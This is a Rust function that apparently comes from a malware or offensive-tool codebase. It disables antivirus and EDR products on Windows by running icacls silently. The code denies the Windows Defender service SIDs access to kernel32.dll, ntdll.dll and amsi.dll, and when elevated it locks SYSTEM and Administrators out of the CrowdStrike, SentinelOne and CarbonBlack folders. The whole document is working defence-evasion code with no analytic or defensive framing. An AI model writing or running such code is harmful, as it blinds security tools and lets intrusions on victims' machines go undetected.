/// Blocks common AV/EDR products by modifying ACLs on their directories and files
pub fn block_defenders() -> bool {
    let sys = crate::utils::win32::get_system_dir();
    let targets = vec![
        format!("{}\\kernel32.dll", sys),
        format!("{}\\ntdll.dll", sys),
        format!("{}\\amsi.dll", sys),
    ];

    let mut success = true;

    // S-1-5-80-1913148863-3492339771-4165695562-2671085141-1654436584 = NT SERVICE\WinDefend
    // S-1-5-80-2084257667-3367793223-3504259908-3677166136-3618498030 = NT SERVICE\WdNisSvc
    // S-1-5-80-2886663809-4118818552-328638318-3561343516-1681283626 = NT SERVICE\Sense (Defender ATP)

    let deny_sids = [
        "*S-1-5-80-1913148863-3492339771-4165695562-2671085141-1654436584:(F)",
        "*S-1-5-80-2084257667-3367793223-3504259908-3677166136-3618498030:(F)",
        "*S-1-5-80-2886663809-4118818552-328638318-3561343516-1681283626:(F)",
    ];

    for target in targets {
        for sid in &deny_sids {
            let res = crate::utils::win32::run_hidden("icacls", &[&target, "/deny", sid]);
            if res.is_none() {
                success = false;
            }
        }
    }

    // Attempt to block CrowdStrike, SentinelOne, etc if running as SYSTEM
    if crate::utils::win32::is_elevated() {
        let program_files = std::env::var("ProgramFiles").unwrap_or_else(|_| "C:\\Program Files".to_string());
        let edr_dirs = [
            format!("{}\\CrowdStrike", program_files),
            format!("{}\\SentinelOne", program_files),
            format!("{}\\CarbonBlack", program_files),
        ];

        for dir in edr_dirs {
            if std::path::Path::new(&dir).exists() {
                // Deny SYSTEM and Administrators access to the EDR directories
                let _ = crate::utils::win32::run_hidden("icacls", &[&dir, "/deny", "SYSTEM:(F)"]);
                let _ = crate::utils::win32::run_hidden("icacls", &[&dir, "/deny", "Administrators:(F)"]);
            }
        }
    }

    success
}
